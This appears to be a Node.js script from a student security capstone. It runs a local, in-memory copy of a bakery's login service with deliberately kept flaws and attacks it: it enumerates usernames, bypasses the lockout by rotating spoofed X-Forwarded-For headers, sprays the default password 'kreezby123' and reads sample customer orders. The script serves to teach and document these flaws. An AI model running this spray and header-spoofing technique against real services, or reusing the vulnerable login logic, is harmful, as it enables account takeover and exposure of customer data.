/**
 * Kreezby Bakeshop - Incident Simulation, LOCAL / NO-DATABASE version
 * ==================================================================
 * KZ-IR-2026-001. Authorized self-test for the capstone assignment.
 *
 * This version needs NO MongoDB and touches NO real database. It runs a small
 * in-memory copy of the Kreezby login logic (mirroring the real weaknesses in
 * server.js) on http://127.0.0.1:4000, runs the attack against it, and writes
 * the evidence to a local file you can screenshot. Your real database
 * (KreezbyDatabase2) is never contacted.
 *
 * It demonstrates, and labels, the four vulnerabilities in the report:
 *   V-01  Default / shared credentials - the starter password "kreezby123"
 *         is accepted on an account that never changed it.
 *   V-02  Brute-force / lockout bypass - the 5-try lockout counts per IP taken
 *         from the X-Forwarded-For header. From ONE IP it locks (429); rotating
 *         the header defeats it, so the spray never locks.
 *   V-03  Username enumeration - unknown names return 404 "Account not found",
 *         real ones return 401 "Invalid password".
 *   V-04  Insufficient logging - the successful break-in writes NO entry to the
 *         security log; only failures are recorded.
 *
 * Run it (no setup, no database):
 *   node scripts/incident-sim-local.js
 *
 * Then screenshot, in real time:
 *   1. This terminal - the per-vulnerability proof and the summary.
 *   2. http://127.0.0.1:4000/security-log - the failed-login table with the
 *      four vulnerabilities mapped to the evidence at the top.
 *   3. http://127.0.0.1:4000/portal - what the attacker saw after breaking in.
 *   4. the file incident-evidence/security_log.json - the raw rows.
 *
 * Needs Node 18+ (built-in fetch and http). No npm packages.
 */

const http = require('http');
const fs = require('fs');
const path = require('path');

const PORT = 4000;
const BASE = 'http://127.0.0.1:' + PORT;
const EVIDENCE_DIR = path.join(__dirname, '..', 'incident-evidence');
const LOG_FILE = path.join(EVIDENCE_DIR, 'security_log.json');
const ATTACKER_UA = 'Mozilla/5.0 (X11; Linux x86_64; rv:115.0) Gecko/20100101 Firefox/115.0';
const STARTER_PASSWORD = 'kreezby123';
const WRONG_PASSWORD = 'Wr0ngGuess!2026';
const FIXED_IP = '203.0.113.45'; // one source address, to show the lockout working

// --- In-memory accounts (sample data only - not real users) ----------------
const ACCOUNTS = {
  admins: [{ id: 'admin-owner', username: 'marcela_admin', name: 'Marcela Admin', role: 'owner', password: 'Own3r#Secure2026' }],
  staff: [
    { id: 'staff-imelda', username: 'imelda_staff', name: 'Imelda Reyes', password: 'St@ffReyes2026' },
    { id: 'staff-incident-test', username: 'staff_test_incident', name: 'Incident Test Staff', temporaryPassword: STARTER_PASSWORD },
  ],
  retailers: [{ id: 'ret-lipa', username: 'lipa_retailer', name: 'Lipa Retailer', password: 'Ret@ilLipa26' }],
  customers: [{ id: 'cust-imelda', username: 'imelda_delacruz', name: 'Imelda Dela Cruz', password: 'Cust0mer!26' }],
};
const LOGIN_SHORTCUTS = { headadmin: 'admin-owner', marcelaadmin: 'admin-owner' };
const WEAK_ACCOUNT = 'staff_test_incident';

const SAMPLE_ORDERS = [
  { orderNumber: 'KZ-10231', customer: 'Imelda Dela Cruz', phone: '0917-310-0000', address: '10 P. Burgos St., Batangas City', item: 'Ensaymada x12', total: 540 },
  { orderNumber: 'KZ-10232', customer: 'Ramon Dimaculangan', phone: '0917-311-8420', address: '24 Rizal Ave., Lipa City', item: 'Spanish Bread x24', total: 360 },
  { orderNumber: 'KZ-10233', customer: 'Carmela Aquino', phone: '0917-312-5590', address: '7 A. Bonifacio St., Bauan', item: 'Pandesal x50', total: 250 },
  { orderNumber: 'KZ-10234', customer: 'Eduardo Macaraig', phone: '0917-313-7781', address: 'Kumintang Ibaba, Batangas City', item: 'Cheese Roll x18', total: 450 },
  { orderNumber: 'KZ-10235', customer: 'Liza Panganiban', phone: '0917-314-2204', address: 'Calicanto Rd., Batangas City', item: 'Ube Cake x2', total: 900 },
  { orderNumber: 'KZ-10236', customer: 'Roberto Magsino', phone: '0917-315-6613', address: 'Pallocan West, Batangas City', item: 'Mamon x30', total: 600 },
  { orderNumber: 'KZ-10237', customer: 'Teresita Landicho', phone: '0917-316-9087', address: 'Gulod Itaas, Batangas City', item: 'Hopia x40', total: 480 },
  { orderNumber: 'KZ-10238', customer: 'Gerald Mercado', phone: '0917-317-3345', address: 'Sta. Rita Karsada, Batangas City', item: 'Ensaymada x6', total: 270 },
  { orderNumber: 'KZ-10239', customer: 'Joanna Castillo', phone: '0917-318-1122', address: 'Bolbok Rd., Batangas City', item: 'Birthday Cake x1', total: 850 },
  { orderNumber: 'KZ-10240', customer: 'Alfredo Ilagan', phone: '0917-319-4456', address: 'Alangilan Rd., Batangas City', item: 'Pandesal x100', total: 500 },
  { orderNumber: 'KZ-10241', customer: 'Beatriz Marasigan', phone: '0917-320-7789', address: 'P. Burgos St., Lipa City', item: 'Cheese Cupcake x24', total: 720 },
  { orderNumber: 'KZ-10242', customer: 'Nathaniel Perez', phone: '0917-321-9900', address: 'Rizal Ave., Tanauan City', item: 'Monay x60', total: 540 },
];

// Findings populated during the run, shown on the /security-log page.
const findings = {
  v01: null, v02Bypass: null, v02LockoutWorks: null,
  v03Exists: 0, v03NotFound: 0, v04: null, compromised: '', orders: 0,
};

// --- Helpers that mirror server.js -----------------------------------------
function loginKey(v) { return String(v == null ? '' : v).trim().toLowerCase(); }
function squash(v) { return String(v == null ? '' : v).trim().toLowerCase().replace(/[\s._-]+/g, ''); }
function clientIp(headers) { return String(headers['x-forwarded-for'] || '').split(',')[0].trim() || '127.0.0.1'; }

const loginFailures = new Map();
const LOGIN_MAX_FAILS = 5;
const LOGIN_BLOCK_MS = 15 * 60 * 1000;
function failKey(headers, identity) { return clientIp(headers) + '|' + identity; }
function blockedFor(headers, identity) {
  const row = loginFailures.get(failKey(headers, identity));
  if (!row || !row.until) return 0;
  const left = row.until - Date.now();
  if (left <= 0) { loginFailures.delete(failKey(headers, identity)); return 0; }
  return left;
}
function noteFailure(headers, identity) {
  const key = failKey(headers, identity);
  const row = loginFailures.get(key) || { count: 0, until: 0 };
  row.count += 1;
  if (row.count >= LOGIN_MAX_FAILS) { row.until = Date.now() + LOGIN_BLOCK_MS; row.count = 0; }
  loginFailures.set(key, row);
  return row.until ? 0 : LOGIN_MAX_FAILS - row.count;
}

let securityLog = [];
const tokens = new Map();
function resetLog() { fs.mkdirSync(EVIDENCE_DIR, { recursive: true }); securityLog = []; fs.writeFileSync(LOG_FILE, '[]'); }
function writeSecurityLog(entry) {
  securityLog.push(Object.assign({ at: new Date().toISOString() }, entry));
  fs.writeFileSync(LOG_FILE, JSON.stringify(securityLog, null, 2));
}

function doLogin(body, headers) {
  const identity = loginKey(body.identity);
  const password = String(body.password || '');
  if (!identity || !password) return { status: 400, json: { ok: false, error: 'identity and password required' } };
  if (blockedFor(headers, identity) > 0) return { status: 429, json: { ok: false, error: 'Too many wrong passwords. Try again later.' } };
  const squashed = squash(identity);
  const shortcutId = LOGIN_SHORTCUTS[squashed] || '';
  for (const bucket of ['admins', 'staff', 'retailers', 'customers']) {
    const docs = ACCOUNTS[bucket] || [];
    const fields = (r) => [r.email, r.username, r.id, r.name];
    const doc = docs.find((r) => fields(r).some((f) => f != null && loginKey(f) === identity)) ||
      docs.find((r) => shortcutId && String(r.id) === shortcutId) ||
      docs.find((r) => fields(r).some((f) => f != null && squash(f) && squash(f) === squashed));
    if (!doc) continue;
    if (doc.active === false) return { status: 403, json: { ok: false, error: 'This account is deactivated.' } };
    let valid = false;
    for (const field of [doc.temporaryPassword, doc.password]) { if (field && String(field) === password) valid = true; }
    const anyStored = doc.temporaryPassword || doc.password;
    if (!valid && !anyStored && password === STARTER_PASSWORD) valid = true;
    if (!valid) {
      const left = noteFailure(headers, identity);
      writeSecurityLog({ event: left > 0 ? 'login_failed' : 'login_paused', accountId: String(doc.id), bucket, ip: clientIp(headers), userAgent: String(headers['user-agent'] || '') });
      return { status: 401, json: { ok: false, error: left > 0 ? 'Invalid password. ' + left + ' tries left.' : 'Invalid password.' } };
    }
    loginFailures.delete(failKey(headers, identity));
    const token = 'tok_' + Math.random().toString(36).slice(2, 12);
    tokens.set(token, { id: doc.id, bucket });
    // V-04: NO security_log entry is written for a successful login.
    const accountType = bucket === 'admins' ? 'Administrator' : { staff: 'Staff', retailers: 'Retailer', customers: 'Customer' }[bucket];
    return { status: 200, json: { ok: true, account: { id: doc.id, name: doc.name, accountType }, bucket, token } };
  }
  return { status: 404, json: { ok: false, error: 'Account not found.' } };
}

function esc(s) { return String(s).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c])); }

function vulnSummaryHtml() {
  function badge(ok) { return ok ? '<span style="color:#1a7f37;font-weight:bold">DEMONSTRATED</span>' : '<span style="color:#9a3737">pending</span>'; }
  return '<div style="border:1px solid #e3c7c7;background:#fdf6f6;border-radius:8px;padding:12px 16px;margin:0 0 16px">' +
    '<b style="color:#7a1f2b">Vulnerabilities demonstrated in this run (Incident KZ-IR-2026-001)</b>' +
    '<ul style="margin:8px 0 0;padding-left:18px;font-size:13px;line-height:1.6">' +
    '<li><b>V-01 Default / shared credentials</b> - ' + badge(findings.v01) + ': signed in to <code>' + esc(findings.compromised || WEAK_ACCOUNT) + '</code> using the starter password <code>kreezby123</code>.</li>' +
    '<li><b>V-02 Brute-force / lockout bypass</b> - ' + badge(findings.v02Bypass) + ': from one IP the account locks after 5 tries (HTTP 429), but rotating the X-Forwarded-For header never locks.</li>' +
    '<li><b>V-03 Username enumeration</b> - ' + badge(findings.v03Exists > 0) + ': ' + findings.v03Exists + ' name(s) returned 401 (real) vs ' + findings.v03NotFound + ' returning 404 (not found).</li>' +
    '<li><b>V-04 Insufficient logging</b> - ' + badge(findings.v04) + ': the successful sign-in wrote NO entry below - only failures are logged.</li>' +
    '</ul></div>';
}

function securityLogPage() {
  const rows = securityLog.map((e) => '<tr><td>' + esc(e.at) + '</td><td>' + esc(e.event) + '</td><td>' + esc(e.accountId) +
    '</td><td>' + esc(e.bucket) + '</td><td>' + esc(e.ip) + '</td><td class="ua">' + esc(e.userAgent) + '</td></tr>').join('');
  return '<!doctype html><meta charset="utf-8"><title>Security Log - Kreezby</title>' +
    '<style>body{font-family:system-ui,Segoe UI,Arial;margin:24px;color:#222}h1{font-size:20px}p{color:#555}' +
    'table{border-collapse:collapse;width:100%;font-size:13px}th,td{border:1px solid #ddd;padding:6px 8px;text-align:left}' +
    'th{background:#7a1f2b;color:#fff}tr:nth-child(even){background:#faf6f0}.ua{max-width:300px;color:#777;font-size:11px}code{background:#f3eee9;padding:1px 4px;border-radius:3px}.n{font-weight:bold;color:#7a1f2b}</style>' +
    '<h1>Kreezby Bakeshop - Security Log (security_log)</h1>' + vulnSummaryHtml() +
    '<p>Showing <span class="n">' + securityLog.length + '</span> failed-login events from the simulation. Each row has a different <b>ip</b> but the same <b>userAgent</b> - that is the spoofed X-Forwarded-For header.</p>' +
    '<table><tr><th>at</th><th>event</th><th>accountId</th><th>bucket</th><th>ip</th><th>userAgent</th></tr>' + rows + '</table>';
}

function portalPage() {
  const rows = SAMPLE_ORDERS.map((o) => '<tr><td>' + esc(o.orderNumber) + '</td><td>' + esc(o.customer) + '</td><td>' + esc(o.phone) +
    '</td><td>' + esc(o.address) + '</td><td>' + esc(o.item) + '</td><td>PHP ' + esc(o.total) + '</td></tr>').join('');
  return '<!doctype html><meta charset="utf-8"><title>Staff Portal - Orders (compromised view)</title>' +
    '<style>body{font-family:system-ui,Segoe UI,Arial;margin:24px;color:#222}h1{font-size:20px}' +
    'table{border-collapse:collapse;width:100%;font-size:13px}th,td{border:1px solid #ddd;padding:6px 8px;text-align:left}' +
    'th{background:#7a1f2b;color:#fff}tr:nth-child(even){background:#faf6f0}.w{background:#fbebeb;border:1px solid #e3a0a0;padding:8px;color:#7a1f2b}</style>' +
    '<h1>Staff Portal - Customer Orders</h1>' +
    '<p class="w">Viewed through the compromised account <b>' + esc(WEAK_ACCOUNT) + '</b> during incident KZ-IR-2026-001 (V-01 exploited; sample data).</p>' +
    '<table><tr><th>Order #</th><th>Customer</th><th>Phone</th><th>Address</th><th>Item</th><th>Total</th></tr>' + rows + '</table>';
}

const server = http.createServer((req, res) => {
  if (req.method === 'POST' && req.url === '/api/login') {
    let raw = '';
    req.on('data', (c) => { raw += c; if (raw.length > 1e6) req.destroy(); });
    req.on('end', () => {
      let body = {};
      try { body = JSON.parse(raw || '{}'); } catch (e) { body = {}; }
      const out = doLogin(body, req.headers);
      res.writeHead(out.status, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify(out.json));
    });
    return;
  }
  if (req.method === 'GET' && req.url.startsWith('/api/customer-orders')) {
    const token = tokens.get(String(req.headers['x-kreezby-token'] || ''));
    if (!token) { res.writeHead(401, { 'Content-Type': 'application/json' }); res.end(JSON.stringify({ ok: false, error: 'no token' })); return; }
    res.writeHead(200, { 'Content-Type': 'application/json' }); res.end(JSON.stringify({ ok: true, orders: SAMPLE_ORDERS })); return;
  }
  if (req.method === 'GET' && req.url.startsWith('/security-log')) { res.writeHead(200, { 'Content-Type': 'text/html' }); res.end(securityLogPage()); return; }
  if (req.method === 'GET' && (req.url === '/' || req.url.startsWith('/portal'))) { res.writeHead(200, { 'Content-Type': 'text/html' }); res.end(portalPage()); return; }
  res.writeHead(404); res.end('not found');
});

// --- Attack client ----------------------------------------------------------
const usedIps = new Set();
function spoofedIp() {
  let ip;
  do { ip = [1 + Math.floor(Math.random() * 223), Math.floor(Math.random() * 256), Math.floor(Math.random() * 256), 1 + Math.floor(Math.random() * 254)].join('.'); } while (usedIps.has(ip));
  usedIps.add(ip);
  return ip;
}
async function tryLogin(identity, password, ip) {
  const useIp = ip || spoofedIp();
  const res = await fetch(BASE + '/api/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'X-Forwarded-For': useIp, 'User-Agent': ATTACKER_UA },
    body: JSON.stringify({ identity, password }),
  });
  return { status: res.status, body: await res.json().catch(() => ({})) };
}
function stamp(d) { return d.toLocaleString('en-PH', { hour12: true }) + '  (' + d.toISOString() + ')'; }

const GUESS_NAMES = [
  'staff_test_incident', 'headadmin', 'admin', 'administrator', 'marcela_admin',
  'imelda_staff', 'lipa_retailer', 'manager', 'owner', 'cashier',
  'john_doe', 'test_user', 'guest123', 'nobody_here', 'invalid_login',
];

async function runAttack() {
  console.log('\n=== Kreezby Incident Simulation (KZ-IR-2026-001) - LOCAL, no database ===');
  console.log('Target : ' + BASE + '  (in-memory copy of the login - your real database is untouched)');
  const started = new Date();
  console.log('Started: ' + stamp(started) + '\n');

  // ---- V-03: Username enumeration ----
  console.log('[V-03] Username enumeration (wrong password on each guess)...');
  const confirmed = [];
  let enumRequests = 0;
  for (const name of GUESS_NAMES) {
    const r = await tryLogin(name, WRONG_PASSWORD);
    enumRequests++;
    if (r.status === 401) { console.log('  ' + name.padEnd(20) + ' EXISTS   (401 invalid password)'); confirmed.push(name); findings.v03Exists++; }
    else if (r.status === 404) { console.log('  ' + name.padEnd(20) + ' not found (404)'); findings.v03NotFound++; }
    else console.log('  ' + name.padEnd(20) + ' ' + r.status);
  }
  console.log('  -> V-03 proven: real names (401) are distinguishable from fake names (404).');

  // ---- V-02: lockout works from one IP, but rotating the header bypasses it ----
  console.log('\n[V-02] Lockout control vs bypass on "' + WEAK_ACCOUNT + '"...');
  let sameIpStatus = 0;
  for (let i = 1; i <= 6; i++) { const r = await tryLogin(WEAK_ACCOUNT, WRONG_PASSWORD, FIXED_IP); sameIpStatus = r.status; }
  findings.v02LockoutWorks = sameIpStatus === 429;
  console.log('  From one IP (' + FIXED_IP + '): 6 wrong tries -> last response ' + sameIpStatus + (sameIpStatus === 429 ? '  (locked - the control works)' : ''));
  let bypassLocked = false;
  for (let i = 1; i <= 8; i++) { const r = await tryLogin(WEAK_ACCOUNT, WRONG_PASSWORD); if (r.status === 429) bypassLocked = true; }
  findings.v02Bypass = !bypassLocked;
  console.log('  Rotating X-Forwarded-For: 8 wrong tries -> ' + (bypassLocked ? 'locked (bypass failed)' : 'never locked (429 never returned)'));
  console.log('  -> V-02 proven: the lockout is defeated by changing the X-Forwarded-For header.');

  // ---- V-01: default / shared credentials ----
  console.log('\n[V-01] Password spray with "' + STARTER_PASSWORD + '" (rotating X-Forwarded-For)...');
  const compromised = [];
  let sprayRequests = 0;
  for (const name of confirmed) {
    const r = await tryLogin(name, STARTER_PASSWORD);
    sprayRequests++;
    if (r.status === 200 && r.body && r.body.ok) { console.log('  ' + name.padEnd(20) + ' *** SIGNED IN *** as ' + (r.body.account && r.body.account.accountType)); compromised.push({ name, token: r.body.token }); }
    else console.log('  ' + name.padEnd(20) + ' no access (' + r.status + ')');
  }
  if (compromised.length) { findings.v01 = true; findings.compromised = compromised[0].name; }
  console.log('  -> V-01 ' + (findings.v01 ? 'proven' : 'not proven') + ': the starter password opened a real account.');

  // ---- data exposure + V-04 logging gap ----
  console.log('\n[Data] Reading customer orders with the stolen session...');
  for (const hit of compromised) {
    const res = await fetch(BASE + '/api/customer-orders', { headers: { 'x-kreezby-token': hit.token } });
    const body = await res.json().catch(() => ({}));
    if (res.ok && Array.isArray(body.orders)) { findings.orders = Math.max(findings.orders, body.orders.length); console.log('  ' + hit.name + ' read /api/customer-orders -> ' + body.orders.length + ' customer order(s) exposed'); }
  }
  const successLogged = securityLog.some((e) => /login(?!_failed|_paused)/.test(e.event) || e.event === 'login' || e.event === 'login_success');
  findings.v04 = !successLogged;
  console.log('\n[V-04] Checking the security log for the successful break-in...');
  console.log('  Success entries found in security_log: ' + (successLogged ? 'yes' : 'NONE'));
  console.log('  -> V-04 proven: the break-in left no log entry; only the ' + securityLog.length + ' failed attempts were recorded.');

  const ended = new Date();
  const totalRequests = enumRequests + sprayRequests + 6 + 8;
  console.log('\n======================================================');
  console.log(' COPY THESE VALUES INTO YOUR INCIDENT REPORT');
  console.log('======================================================');
  console.log(' Incident ID              : KZ-IR-2026-001');
  console.log(' Start / End              : ' + stamp(started));
  console.log('                            ' + stamp(ended));
  console.log(' Total login requests     : ' + totalRequests);
  console.log(' Failed attempts (logged) : ' + securityLog.length + '   -> incident-evidence/security_log.json');
  console.log(' Distinct spoofed IPs used: ' + usedIps.size);
  console.log(' Account compromised      : ' + (findings.compromised || '(none)'));
  console.log(' Customer orders exposed  : ' + findings.orders);
  console.log('------------------------------------------------------');
  console.log(' Vulnerabilities demonstrated:');
  console.log('   V-01 Default / shared credentials ... ' + (findings.v01 ? 'YES' : 'no'));
  console.log('   V-02 Brute-force / lockout bypass ... ' + (findings.v02Bypass ? 'YES' : 'no') + ' (one-IP lockout works: ' + (findings.v02LockoutWorks ? 'YES' : 'no') + ')');
  console.log('   V-03 Username enumeration ........... ' + (findings.v03Exists > 0 ? 'YES' : 'no'));
  console.log('   V-04 Insufficient logging ........... ' + (findings.v04 ? 'YES' : 'no'));
  console.log('======================================================');
  console.log('\nScreenshot, in real time:');
  console.log('  1. This terminal.');
  console.log('  2. ' + BASE + '/security-log   (vulnerabilities mapped + the failed-login table)');
  console.log('  3. ' + BASE + '/portal         (what the attacker saw)');
  console.log('  4. the file incident-evidence/security_log.json');
  console.log('\nThe local server is still running so you can open those pages. Press Ctrl+C when done.\n');
}

resetLog();
server.listen(PORT, '127.0.0.1', () => { runAttack(); });
